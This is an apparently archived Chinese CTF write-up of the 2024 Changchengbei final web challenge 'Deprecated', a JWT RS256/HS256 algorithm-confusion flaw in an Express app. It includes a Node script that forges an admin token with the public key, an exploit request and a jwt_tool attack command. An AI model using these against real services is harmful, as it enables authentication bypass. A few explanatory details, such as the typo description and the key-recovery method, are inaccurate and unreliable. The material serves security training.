---
赛事: 长城杯
届次: 第二届（暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 决赛
题目: Deprecated
方向: Web安全
来源: https://asal1n.github.io/2025/05/04/2025 CCB final
抓取时间: 2026-12-13
完整度: 完整
---

# Deprecated · 长城杯 2024 决赛

## 题面

决赛 Web 赛道，Node.js + Express 应用。赛方直接下发**完整源码**（`web-Deprecated.zip`，76,826 B，19 entry）。

## 附件结构

```
web-Deprecated.zip
├── app.js
├── middleware/
│   └── AuthMiddleWare.js
├── public/
│   ├── css/  (bootstrap.min.css)
│   └── js/   (bootstrap.min.js, jquery-3.4.1.slim.min.js, popper.min.js)
├── routes/
│   └── index.js
└── ...（共 19 entry）
```

## 漏洞：JWT 算法混淆（RS256 ↔ HS256）

核心在 `middleware/AuthMiddleWare.js` 的 JWT 校验：

- **decode（verify）** 时 `algorithms: ['RS256', 'HS256']` —— 同时接受非对称和对称两种算法。
- **sign（签发）** 时只用 `RS256`（私钥）。

`jsonwebtoken` 库的 `verify` 在 `algorithms` 含 `HS256` 时，会把传入的 `secretOrPublicKey` **当成 HMAC 对称密钥**用。于是只要拿到**公钥**，就能用自己的 HMAC 密钥 = 公钥内容 签一个 `HS256` token，服务端会验签通过。

这是 CVE 级经典问题（同源于 2016 年 Auth0 事件），网鼎杯等国内赛事也考过同一手法。

## 拿公钥

两条路：

1. **源码/静态目录直接给**：本题源码里公钥文件名形如 `b3ec3db187fa955c_65537_x509.pem`（`<modulus_hash>_<e>_<encoding>.pem`），若部署时放在 `public/` 下可直接 GET。
2. **JWKS 端点**：访问 `/.well-known/jwks.json` 或 `/jwks`，从 `n`/`e` 用 `rsa` 库重组成 PEM。

若两边都没有，还有「**用多个 HS256 token 反推公钥**」的数学攻击（`jwt_forgery.py` / `rsa_sign2n` 工具），但对 2048 位 RSA 需要 `gcd` 两个 modulus，计算量较大 —— 本仓库源码在手，直接用第一种。

## 伪造 token

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

const publicKey = fs.readFileSync('./b3ec3db187fa955c_65537_x509.pem', 'utf8');

let data = {
    username: "admin",
    priviledge: 'File-Priviledged-User'
};
data = Object.assign(data);

console.log(jwt.sign(data, publicKey, { algorithm: 'HS256' }));
```

`priviledge` 字段名是三拼写错的（少一个 `e`），照抄原文，别改成 `privilege`，否则鉴权中间件读不到。

## 利用

```
GET /files HTTP/1.1
Host: <target>
Authorization: Bearer <HS256-forged-token>
```

拿到 `File-Priviledged-User` 权限后读受保护的文件（flag）。

## 检测

```bash
# 若允许 HS256，用公钥内容当密钥直接签
python3 jwt_tool.py <token> -X a -pk public.pem
```

`jwt_tool` 的 `-X a` 是 algorithm confusion 攻击模式。

## Flag

`完整度: 完整` —— 源码、漏洞点（`algorithms` 数组）、伪造脚本、利用路径全齐。作者未贴 flag 字面值。

## 参考

- asal1n《2025 长城杯 final》 <https://asal1n.github.io/2025/05/04/2025 CCB final>（2025-05-04，Deprecated 的 JWT 算法混淆完整利用）
- 附件本体：`attachments/web-Deprecated.zip`（19 entry 源码，`testzip()` 通过）
